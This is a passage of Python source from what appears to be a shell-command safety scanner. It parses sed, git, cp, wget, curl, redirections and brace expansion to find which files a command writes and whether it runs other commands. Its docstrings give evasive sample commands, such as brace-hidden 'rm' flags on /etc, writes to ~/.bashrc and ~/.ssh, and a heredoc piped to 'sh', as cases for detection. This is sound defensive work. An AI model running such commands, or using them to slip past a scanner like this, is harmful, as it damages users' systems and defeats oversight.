        return _sort_facts(argv)[1]
    if head == "sed":
        return _sed_script_facts(argv)[1]
    if head == "git":
        found = _first_subcommand("git", list(argv[1:]))
        if found is None or found[0] != "grep":
            return False
        for token in found[1]:
            if token == "--":
                break
            if token.startswith("--"):
                name = token[2:].split("=", 1)[0]
                if len(name) >= 2 and GIT_GREP_PAGER_OPTION.startswith(name):
                    return True
            elif token.startswith("-") and "O" in token[1:]:
                return True
    return False


def _sed_script_facts(argv: Sequence[str]) -> tuple[list[str], bool]:
    """``sed`` → (the files its script writes with ``w`` / ``W`` / ``s///w``, whether it runs a command).

    sed(1), D-54. The options are read first (:data:`SED_FLAG_LETTERS`, :data:`SED_LONG_OPTIONS`):
    every ``-e`` / ``--expression`` value is a script, joined by newlines; with none, the first
    operand is the script. ``-f`` / ``--file`` names a script file nobody has read, and an option
    this scanner does not know, or one that is ambiguous, cannot be reasoned about — both count as
    running a command. The script is then parsed by :func:`_sed_script_commands` and never
    substring-matched (a regex may contain ``w out``).
    """
    scripts: list[str] = []
    operands: list[str] = []
    runs_command = False
    index = 1
    while index < len(argv):
        token = argv[index]
        index += 1
        if token == "--":
            operands.extend(argv[index:])
            break
        if token.startswith("--"):
            name, equals, value = token[2:].partition("=")
            matches = [opt for opt in SED_LONG_OPTIONS if opt.startswith(name)]
            option = name if name in SED_LONG_OPTIONS else (matches[0] if len(matches) == 1 else "")
            if not name or not option:
                runs_command = True
            elif option in ("expression", "file", "line-length"):
                if not equals:
                    value = argv[index] if index < len(argv) else ""
                    index += 1
                if option == "expression":
                    scripts.append(value)
                elif option == "file":
                    runs_command = True
            continue
        if token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                if letter in SED_FLAG_LETTERS:
                    continue
                if letter in "efl":
                    value = token[position + 1:]
                    if not value:
                        value = argv[index] if index < len(argv) else ""
                        index += 1
                    if letter == "e":
                        scripts.append(value)
                    elif letter == "f":
                        runs_command = True
                elif letter != "i":
                    runs_command = True  # an option we do not know: assume the worst
                break  # `i` takes the rest of the cluster as a backup suffix
            continue
        operands.append(token)
    if not scripts and not runs_command and operands:
        scripts.append(operands[0])
    targets, runs = _sed_script_commands("\n".join(scripts))
    return targets, runs_command or runs


def _sed_script_commands(script: str) -> tuple[list[str], bool]:
    """Walk one sed script command by command: (``w`` / ``W`` / ``s///w`` files, runs a command).

    Commands are separated by ``;``, a newline, ``{`` and ``}``. Each is: optional addresses
    (digits, ``$``, ``/re/`` or ``\\cREc`` with ``I``/``M``, ``first~step``, ``,addr2`` including
    ``+N`` / ``~N``) and ``!``, then one command letter by :data:`SED_NO_ARGUMENT_COMMANDS` and its
    siblings. ``w`` / ``W`` take the rest of the line as a file, ``e`` runs a command, ``s`` is
    read as delimiter, regex, replacement, flags (``e`` runs a command, ``w`` takes the rest of
    the line as a file). A character that is not a command, or a part that never terminates, counts
    as running a command: when the scanner cannot read the script, it assumes the worst.
    """
    targets: list[str] = []
    length = len(script)

    def line_end(start: int) -> int:
        end = script.find("\n", start)
        return length if end < 0 else end

    def delimited(start: int, delimiter: str) -> int:
        """Index just past the closing delimiter (backslash escapes the next character), or -1."""
        position = start
        while position < length:
            char = script[position]
            if char == "\\":
                position += 2
                continue
            if char == delimiter:
                return position + 1
            position += 1
        return -1

    def address(start: int, second: bool) -> int:
        """Index past an address at ``start``, ``start`` if there is none, -2 if malformed."""
        if start >= length:
            return start
        char = script[start]
        if char.isdigit() or (second and char in "+~"):
            end = start + 1
            while end < length and script[end].isdigit():
                end += 1
            if char.isdigit() and end < length and script[end] == "~":
                end += 1
                while end < length and script[end].isdigit():
                    end += 1
            return end
        if char == "$":
            return start + 1
        if char in "/\\":
            if char == "/":
                end = delimited(start + 1, "/")
            else:
                end = delimited(start + 2, script[start + 1]) if start + 1 < length else -1
            if end < 0:
                return -2
            while end < length and script[end] in SED_ADDRESS_FLAGS:
                end += 1
            return end
        return start

    index = 0
    while index < length:
        char = script[index]
        if char in " \t\n;{}":
            index += 1
            continue
        first = address(index, second=False)
        if first == -2:
            return targets, True
        index = first
        while index < length and script[index] in " \t":
            index += 1
        if index < length and script[index] == ",":
            index += 1
            while index < length and script[index] in " \t":
                index += 1
            second = address(index, second=True)
            if second == -2 or second == index:
                return targets, True
            index = second
        while index < length and script[index] in " \t!":
            index += 1
        if index >= length:
            return targets, True  # addresses with no command
        command = script[index]
        index += 1
        if command in "{}":
            continue
        if command == "#":
            index = line_end(index)
        elif command in SED_TEXT_COMMANDS:
            index = line_end(index)
            # a line ending in an ODD number of backslashes continues the text on the next line
            while index < length and (len(script[:index]) - len(script[:index].rstrip("\\"))) % 2:
                index = line_end(index + 1)
        elif command in SED_FILE_COMMANDS:
            index = line_end(index)
        elif command in SED_LABEL_COMMANDS:
            while index < length and script[index] in " \t":
                index += 1
            stops = " \t\n;" if command == ":" else " \t\n;}"
            while index < length and script[index] not in stops:
                index += 1
        elif command == "y":
            if index >= length or script[index] in "\n\\":
                return targets, True
            delimiter = script[index]
            mid = delimited(index + 1, delimiter)
            end = delimited(mid, delimiter) if mid > 0 else -1
            if end < 0:
                return targets, True
            index = end
        elif command in "wW":
            end = line_end(index)
            name = script[index:end].strip()
            if not name:
                return targets, True
            targets.append(name)
            index = end
        elif command == "e":
            return targets, True
        elif command == "s":
            if index >= length or script[index] in "\n\\":
                return targets, True
            delimiter = script[index]
            mid = delimited(index + 1, delimiter)
            end = delimited(mid, delimiter) if mid > 0 else -1
            if end < 0:
                return targets, True
            index = end
            while index < length and script[index] not in " \t\n;}#":
                flag = script[index]
                if flag == "e":
                    return targets, True
                if flag == "w":
                    stop = line_end(index + 1)
                    name = script[index + 1:stop].strip()
                    if not name:
                        return targets, True
                    targets.append(name)
                    index = stop
                    break
                if flag not in SED_SUBSTITUTE_PLAIN_FLAGS:
                    return targets, True
                index += 1
        elif command in SED_NUMBER_COMMANDS:
            while index < length and script[index] in " \t":
                index += 1
            while index < length and script[index].isdigit():
                index += 1
        elif command in SED_NO_ARGUMENT_COMMANDS:
            pass
        else:
            return targets, True
    return targets, False


def _git_directory_prefix(args: list[str]) -> str:
    """CR-54: where ``git -C A -C B …`` runs, as written: each ``-C`` is relative to the previous one.

    Only the global flags before the subcommand are read (the same walk as :func:`_first_subcommand`).
    An absolute or ``~`` value restarts the path; the result is empty when no ``-C`` is given. A value
    holding ``$`` or a backtick stays in the path, so the target built from it is unresolvable and the
    verdict treats it as outside, the way it treats any such write target.
    """
    value_flags = SUBCOMMAND_VALUE_FLAGS.get("git", frozenset())
    prefix = ""
    index = 0
    while index < len(args):
        token = args[index]
        if not token.startswith("-"):
            break
        if token == "-C" and index + 1 < len(args):
            value = args[index + 1]
            if value:
                prefix = value if (not prefix or value.startswith(("/", "~"))) else posixpath.join(prefix, value)
        index += 2 if token in value_flags else 1
    return prefix


def _git_output_targets(subcommand: str, argv: tuple[str, ...]) -> list[str]:
    """The files any ``git`` subcommand writes with ``--output`` or ``git diff --no-index`` reads outside a
    repository, read off the arguments that follow the subcommand.

    ``--output`` is only honoured before a bare ``--`` (after it, everything is a pathspec).
    With ``--no-index`` every operand is a path: git permutes options, so operands on either side
    of the flag count, and a ``--`` is skipped rather than ending the scan. Over-reporting is the
    safe direction here — an extra target only asks when it leaves the project.
    """
    found = _first_subcommand("git", list(argv[1:]))
    if found is None:  # pragma: no cover - the signature already named a subcommand
        return []
    after = found[1]
    outputs: list[str] = []
    operands: list[str] = []
    no_index = False
    options_ended = False
    index = 0
    while index < len(after):
        token = after[index]
        index += 1
        if options_ended:
            operands.append(token)
        elif token == "--":
            options_ended = True
        elif token == GIT_OUTPUT_FLAG:
            if index < len(after):
                outputs.append(after[index])
                index += 1
        elif token.startswith(f"{GIT_OUTPUT_FLAG}="):
            outputs.append(token.split("=", 1)[1])
        elif token == GIT_NO_INDEX_FLAG and subcommand == GIT_NO_INDEX_SUBCOMMAND:
            no_index = True
        elif not token.startswith("-"):
            operands.append(token)
    if subcommand == "archive":
        outputs += _option_values(after, "o", ())
    elif subcommand == "format-patch":
        outputs += _option_values(after, "o", ("output-directory",))
    elif subcommand == "bundle":
        words = [token for token in after if not token.startswith("-")]
        if len(words) >= 2 and words[0] == "create":
            outputs.append(words[1])  # `git bundle create FILE REFS…`
    elif subcommand == "config" and _git_config_tokens_write(after):
        outputs += _option_values(after, "f", ("file",))
    targets = outputs + (operands if no_index else [])
    # git applies `-C DIR` before it opens `--output` or a `--no-index` operand, so a relative one lives under DIR.
    where = _git_directory_prefix(list(argv[1:]))
    if where:
        targets = [t if t.startswith(("/", "~")) else posixpath.join(where, t) for t in targets]
    return targets


def _option_values(tokens: Sequence[str], short: str, longs: Sequence[str]) -> list[str]:
    """Every value of ``-s VALUE`` / ``-sVALUE`` (also last in a cluster) and ``--long VALUE`` / ``--long=VALUE``."""
    values: list[str] = []
    index = 0
    while index < len(tokens):
        token = tokens[index]
        index += 1
        if token == "--":
            break
        if token.startswith("--"):
            name, equals, value = token[2:].partition("=")
            if name in longs:
                if equals:
                    values.append(value)
                elif index < len(tokens):
                    values.append(tokens[index])
                    index += 1
            continue
        if token.startswith("-") and token != "-":
            position = token.find(short, 1)
            if position > 0:
                attached = token[position + 1 :]
                if attached:
                    values.append(attached)
                elif index < len(tokens):
                    values.append(tokens[index])
                    index += 1
    return values


def _repository_name(source: str) -> str:
    """The directory ``git clone URL`` makes in the cwd: the URL's last component without ``.git``.

    ``https://host/org/tool.git`` → ``tool``, matching git's own default (git-clone(1)). A source
    that resolves to nothing (a bare host, a substitution) keeps the sentinel so the write is
    reported as unresolvable rather than silently dropped.
    """
    leaf = _leaf(source.split("?", 1)[0].split("#", 1)[0])
    if leaf.endswith(".git"):
        leaf = leaf[: -len(".git")]
    return leaf or SUBSTITUTION_SENTINEL


def _copy_targets(head: str, rest: list[str]) -> list[str]:
    """Destinations of ``cp``/``mv``/``install``/``rsync`` (PRD §3.2 step 8, finding R6).

    Normally the last positional, but ``-t DIR`` / ``--target-directory[=]DIR`` moves the
    destination into a flag and makes every positional a source — so the targets are the sources'
    names inside DIR (``cp -t ~/.ssh mykey`` writes ``~/.ssh/mykey``). See
    :data:`TARGET_DIRECTORY_COMMANDS` for why ``rsync`` keeps the positional rule.
    """
    if head in TARGET_DIRECTORY_COMMANDS:
        ops = copy_operands(rest)
        if ops.into and ops.destination is not None:
            return [posixpath.join(ops.destination, _leaf(source))
                    for source in ops.sources] or [ops.destination]
        return [ops.destination] if ops.destination is not None else list(ops.sources)
    positionals = [token for token in rest if not token.startswith("-")]
    return positionals[-1:] if len(positionals) >= 2 else positionals


class CopyOperands(NamedTuple):
    """What a ``cp``/``mv``/``install``/``ln`` command copies, and where to."""

    sources: tuple[str, ...]
    destination: Optional[str]
    into: bool
    """The destination was named by ``-t`` / ``--target-directory``: every source lands in it."""
    contents: bool
    """``-T`` / ``--no-target-directory``: the destination is the copy itself, so a directory
    source's CONTENTS land in it under names the command line does not show."""


def copy_operands(rest: Sequence[str]) -> CopyOperands:
    """Split a cp/mv/install/ln argument list (after the program) into sources and destination.

    Reads ``-t DIR``, ``-tDIR``, ``--target-directory[=]DIR`` and a cluster ending in ``t``
    (``-sft DIR``); skips the value of every value-taking option (``-m 755``, ``-S .bak``,
    ``--suffix X``) so it is never read as a path; ``--`` ends the options."""
    positionals: list[str] = []
    target: Optional[str] = None
    no_target = False
    index = 0
    while index < len(rest):
        token = rest[index]
        index += 1
        if token == "--":
            positionals += rest[index:]
            break
        if token.startswith("--"):
            name, eq, value = token.partition("=")
            if name in TARGET_DIRECTORY_FLAGS or (len(name) >= 3 and TARGET_DIRECTORY_FLAGS[1].startswith(name)):
                if eq:
                    target = value
                elif index < len(rest):
                    target, index = rest[index], index + 1
            elif name in NO_TARGET_DIRECTORY_FLAGS:
                no_target = True
            elif name in COPY_VALUE_FLAGS and not eq and name not in ("--backup", "--context"):
                index += 1  # its value is the next word
            continue
        if token.startswith("-") and token != "-":
            letters = token[1:]
            for at, letter in enumerate(letters):
                if letter == "T":
                    no_target = True
                if letter in COPY_VALUE_LETTERS:
                    value = letters[at + 1:]
                    if not value and index < len(rest):
                        value, index = rest[index], index + 1
                    if letter == "t":
                        target = value
                    break
            continue
        positionals.append(token)
    if target is not None and not no_target:
        return CopyOperands(tuple(positionals), target, True, False)
    if len(positionals) >= 2:
        return CopyOperands(tuple(positionals[:-1]), positionals[-1], False, no_target)
    return CopyOperands(tuple(positionals), None, False, no_target)


WGET_VALUE_FLAGS: frozenset[str] = frozenset({
    "-P", "--directory-prefix", "-O", "--output-document", "-o", "--output-file",
    "-a", "--append-output", "-e", "--execute", "-U", "--user-agent", "--header", "-i",
    "--input-file", "-B", "--base", "-t", "--tries", "-T", "--timeout", "-w", "--wait", "--user",
    "--password", "-l", "--level", "-A", "--accept", "-R", "--reject", "-D", "--domains",
    "-X", "--exclude-directories", "-I", "--include-directories",
})
"""wget options whose next word is a value, not a URL (wget(1))."""


def _url_leaves(rest: list[str]) -> list[str]:
    """The file name each URL of a ``wget`` saves under, by default: the last path segment."""
    urls = _positionals(rest, WGET_VALUE_FLAGS)
    return [url.split("?", 1)[0].rstrip("/").rsplit("/", 1)[-1] or SUBSTITUTION_SENTINEL
            for url in urls] or [SUBSTITUTION_SENTINEL]


def _positionals(rest: list[str], value_flags: frozenset[str]) -> list[str]:
    """Arguments that are paths: options dropped, and the value of a value-taking option too."""
    out: list[str] = []
    index = 0
    while index < len(rest):
        token = rest[index]
        if token.startswith("-") and token != "-":
            index += 2 if token in value_flags else 1
            continue
        out.append(token)
        index += 1
    return out


def _leaf(path: str) -> str:
    """The name a copy keeps when it lands in a directory (``src/key`` → ``key``)."""
    return posixpath.basename(path.rstrip("/")) or path


def _flag_values(rest: list[str], flags: tuple[str, ...], *, attached: bool = False) -> list[str]:
    """Values of ``flag VALUE`` / ``flag=VALUE`` occurrences — and, with ``attached``, of a short
    flag written with its value attached (``-C/dir``, ``-d/dir``, ``-ofile``)."""
    values: list[str] = []
    for index, token in enumerate(rest):
        if token in flags and index + 1 < len(rest):
            values.append(rest[index + 1])
        elif any(token.startswith(f"{flag}=") for flag in flags):
            values.append(token.split("=", 1)[1])
        elif attached and len(token) > 2 and any(
                len(flag) == 2 and flag[0] == "-" and flag[1] != "-" and token.startswith(flag)
                for flag in flags):
            values.append(token[2:])
    return values


def _remote_names(rest: list[str]) -> list[str]:
    """``curl -O URL`` writes the URL's basename into the cwd (PRD §3.2 step 8)."""
    if not any(token == "-O" or (token.startswith("-") and not token.startswith("--") and "O" in token)
               for token in rest):
        return []
    urls = [token for token in rest if not token.startswith("-")]
    if not urls:
        return [SUBSTITUTION_SENTINEL]
    return [urls[-1].split("?", 1)[0].rstrip("/").rsplit("/", 1)[-1] or SUBSTITUTION_SENTINEL]


def _sed_files(argv: list[str]) -> list[str]:
    """``sed -i`` rewrites its file arguments in place; the script is not a file."""
    rest = argv[1:]
    has_script_flag = any(
        token in SED_SCRIPT_FLAGS or token.split("=", 1)[0] in SED_SCRIPT_FLAGS for token in rest
    )
    positionals: list[str] = []
    index = 0
    while index < len(rest):
        token = rest[index]
        if token.startswith("-"):
            index += 2 if token in SED_SCRIPT_FLAGS else 1
            continue
        positionals.append(token)
        index += 1
    if has_script_flag:
        return positionals
    return positionals[1:]


# --------------------------------------------------------------------------- tokenizing

def _extract_redirections(text: str) -> tuple[str, list[str], list[str]]:
    """Pull ``>``/``>>`` targets and ``<`` file operands out of one command, returning the rest (PRD §3.2 step 8).

    Heredocs, here-strings and fd duplications are removed without a target. ``shlex`` cannot do this: it has no operator grammar.
    """
    out: list[str] = []
    targets: list[str] = []
    reads: list[str] = []
    index = 0
    quote: str | None = None
    while index < len(text):
        char = text[index]
        if quote:
            out.append(char)
            if char == "\\" and quote in ('"', "`") and index + 1 < len(text):
                out.append(text[index + 1])
                index += 2
                continue
            if char == quote:
                quote = None
            index += 1
            continue
        if char == "\\" and index + 1 < len(text):
            out.append(text[index : index + 2])
            index += 2
            continue
        if char in "'\"`":
            quote = char
            out.append(char)
            index += 1
            continue
        if char in "<>" or (char == "&" and text[index + 1 : index + 2] == ">"):
            operator = ""
            if char == "&":
                operator = "&"
                index += 1
                char = text[index]
            else:
                # A leading fd number is part of the operator (`2>log`), not of the word
                # before it; `&>log` reaches us with the `&` already buffered.
                while out and out[-1].isdigit():
                    out.pop()
                if out and out[-1] == "&":
                    out.pop()
                    operator = "&"
            operator += char
            index += 1
            duplicates_fd = False
            while index < len(text) and text[index] in REDIRECTION_OPERATOR_CHARS:
                duplicates_fd = duplicates_fd or text[index] == "&"
                operator += text[index]
                index += 1
            while index < len(text) and text[index] in " \t":
                index += 1
            # `<`, `>` and `&` are metacharacters: the operand ends at the next one, which starts the next
            # redirection (`2>&1>~/.bashrc`, `<a>~/.bashrc`; CR-51 it5).
            word, index = _read_word(text, index, REDIRECT_WORD_STOPS)
            # `N>&M`, `>&M`, `<&M`, `N>&-` move a file descriptor — no file is named, and the
            # operand (`1`, `-`) is not a command. `&>FILE` and `N>FILE` do name a file, and so
            # does `>&WORD` when WORD is not digits or `-`: bash reads it as `&>WORD` (CR-52 it4).
            if ">" in operator and word and not word.startswith("&"):
                if not duplicates_fd or not FD_DUPLICATION_OPERAND_RE.match(_unquote(word)):
                    targets.append(_unquote(word))
            elif operator == "<" and word and not word.startswith(("&", "(")):
                reads.append(_unquote(word))
            out.append(" ")
            continue
        out.append(char)
        index += 1
    return "".join(out), targets, reads


FD_DUPLICATION_OPERAND_RE = re.compile(r"^(?:[0-9]+|-)-?$")
"""The operand of ``>&`` that duplicates, moves or closes a file descriptor (``2``, ``-``, ``2-``); any
other word after ``>&`` is a file, written like ``&>WORD`` (CR-52 it4)."""

REDIRECT_WORD_STOPS = frozenset("<>&")
"""Metacharacters that end the operand of a redirection. ``;|()`` never reach the operand: the splitter took them."""

HEREDOC_WORD_STOPS = frozenset(";&|<>()")
"""The characters that end a here-document delimiter or here-string operand besides a blank: the
shell's operators (CR-55). ``cat <<E|sh`` pipes to ``sh``; the delimiter is ``E``."""


def _read_word(text: str, index: int, stops: frozenset[str] = frozenset()) -> tuple[str, int]:
    """Read one whitespace-delimited word from ``index``, honouring quotes.

    ``stops`` are unquoted characters that end the word as a blank does and stay in the text."""
    out: list[str] = []
    quote: str | None = None
    while index < len(text):
        char = text[index]
        if quote:
            out.append(char)
            if char == quote:
                quote = None
            index += 1
            continue
        if char == "\\" and index + 1 < len(text):
            out.append(text[index : index + 2])
            index += 2
            continue
        if char in "'\"":
            quote = char
            out.append(char)
            index += 1
            continue
        if char in " \t\n" or char in stops:
            break
        out.append(char)
        index += 1
    return "".join(out), index


def _unquote(word: str) -> str:
    """Drop one level of shell quoting from a single word."""
    try:
        parts = shlex.split(word)
    except ValueError:
        return word.strip("'\"")
    return parts[0] if parts else word


BRACE_EXPANSION_LIMIT = 64
BRACE_SEQUENCE_RE = re.compile(r"^(?:(-?\d+)\.\.(-?\d+)|([A-Za-z])\.\.([A-Za-z]))(?:\.\.(-?\d+))?$")
FLAG_AFTER_BRACE_RE = re.compile(r"[{,]-")


def _brace_expand(word: str) -> list[str] | None:
    """The words an unquoted brace expansion (``a{b,c}d``, ``{1..3}``) in one word stands for (bash(1) "Brace
    Expansion", done before every other expansion). ``[word]`` when it holds none; None when it stands for more
    than :data:`BRACE_EXPANSION_LIMIT` words. Quotes, escapes and ``${…}`` are stepped over; the quotes stay in the
    pieces, which are tokenized afterwards."""
    index = 0
    size = len(word)
    quote = ""
    while index < size:
        char = word[index]
        if quote:
            if char == "\\" and quote == '"':
                index += 2
                continue
            if char == quote:
                quote = ""
            index += 1
            continue
        if char == "\\":
            index += 2
            continue
        if char in "'\"":
            quote = char
            index += 1
            continue
        if char == "$" and word[index + 1 : index + 2] == "{":
            index = _matching_brace(word, index + 1) + 1
            continue
        if char == "{":
            close, alternatives = _brace_alternatives(word, index)
            if close is not None:
                prefix, suffix = word[:index], word[close + 1 :]
                tails = _brace_expand(suffix)
                if tails is None:
                    return None
                out: list[str] = []
                for alternative in alternatives:
                    heads = _brace_expand(alternative)
                    if heads is None:
                        return None
                    for head in heads:
                        for tail in tails:
                            out.append(prefix + head + tail)
                            if len(out) > BRACE_EXPANSION_LIMIT:
                                return None
                return out
        index += 1
    return [word]


def _brace_alternatives(word: str, start: int) -> tuple[int | None, list[str]]:
    """(index of the ``}`` closing the ``{`` at ``start``, the alternatives) — or (None, []) when it is no expansion.

    It is one when a top-level comma separates alternatives, or the body is a sequence (``1..3``, ``a..e``)."""
    depth = 0
    index = start
    quote = ""
    commas: list[int] = []
    size = len(word)
    while index < size:
        char = word[index]
        if quote:
            if char == "\\" and quote == '"':
                index += 2
                continue
            if char == quote:
                quote = ""
        elif char == "\\":
            index += 2
            continue
        elif char in "'\"":
            quote = char
        elif char == "$" and word[index + 1 : index + 2] == "{":
            index = _matching_brace(word, index + 1)
        elif char == "{":
            depth += 1
        elif char == "}":
            depth -= 1
            if depth == 0:
                body = word[start + 1 : index]
                if commas:
                    bounds = [start, *commas, index]
                    return index, [word[bounds[i] + 1 : bounds[i + 1]] for i in range(len(bounds) - 1)]
                sequence = _brace_sequence(body)
                return (index, sequence) if sequence is not None else (None, [])
        elif char == "," and depth == 1:
            commas.append(index)
        index += 1
    return None, []


def _brace_sequence(body: str) -> list[str] | None:
    """``1..3``, ``01..03``, ``a..e`` (optionally ``..STEP``) as the list of its words; None if it is no sequence.

    A sequence larger than the limit is not expanded (None): its members are numbers or letters, never flags."""
    match = BRACE_SEQUENCE_RE.match(body)
    if match is None:
        return None
    first, last, letter_first, letter_last, step_text = match.groups()
    step = abs(int(step_text)) or 1 if step_text else 1
    if first is not None:
        low, high = int(first), int(last)
        width = max(len(first), len(last)) if (first.lstrip("-").startswith("0") or last.lstrip("-").startswith("0")) else 0
    else:
        low, high = ord(letter_first), ord(letter_last)
        width = 0
    if abs(high - low) // step + 1 > BRACE_EXPANSION_LIMIT:
        return None
    direction = 1 if high >= low else -1
    values = range(low, high + direction, direction * step)
    if first is not None:
        return [str(value).zfill(width) if width else str(value) for value in values]
    return [chr(value) for value in values]


def _expand_flag_braces(text: str) -> str:
    """Expand the brace expressions of ``text`` whose words include a flag (CR-05 it5).

    ``rm {-r,-f} /etc/x`` runs ``rm -r -f /etc/x`` and ``rm --{recursive,force} x`` runs ``rm --recursive --force x``;
    the classifier saw one word starting with ``{`` and signed a plain ``rm``. A word is replaced by its expansion only
    when some member starts with ``-`` (or is the command word of ``{rm,-rf,x}``); every other word is left as it is,
    so ``cp a b{1,2}`` keeps its ``{`` and stays an unresolvable target. An expansion too large to enumerate that holds
    a flag makes the whole command the unparsed placeholder."""
    out: list[str] = []
    index = 0
    size = len(text)
    while index < size:
        if text[index] in " \t\n":
            out.append(text[index])
            index += 1
            continue
        word, end = _read_word(text, index)
        if end == index:  # a lone quote or escape _read_word does not advance over
            out.append(text[index])
            index += 1
            continue
        index = end
        if "{" not in word:
            out.append(word)
            continue
        expanded = _brace_expand(word)
        if expanded is None:
            if FLAG_AFTER_BRACE_RE.search(word) or word.startswith("{-"):
                return UNPARSED_SHELL_SIGNATURE
            out.append(word)
        elif expanded != [word] and any(piece.startswith("-") for piece in expanded):
            out.append(" ".join(expanded))
        else:
            out.append(word)
    return "".join(out)


def _tokenize(text: str) -> list[str]:
    """``shlex`` one command; fall back to whitespace on bad quoting.

    ``comments=False`` (CR-53): ``shlex`` would end a word at a ``#`` anywhere in it, unlike bash, and
    hide ``git diff a#b --output=x`` or ``{#;rm x``. The real comments are gone by now, dropped by
    :func:`_join_continuations`, which every command text and every lifted payload goes through."""
    text = _collapse_array_literals(text)
    if "{" in text:
        text = _expand_flag_braces(text)
        if text == UNPARSED_SHELL_SIGNATURE:
            return [UNPARSED_SHELL_SIGNATURE]
    try:
        return shlex.split(text, comments=False)
    except ValueError:
        return text.split()
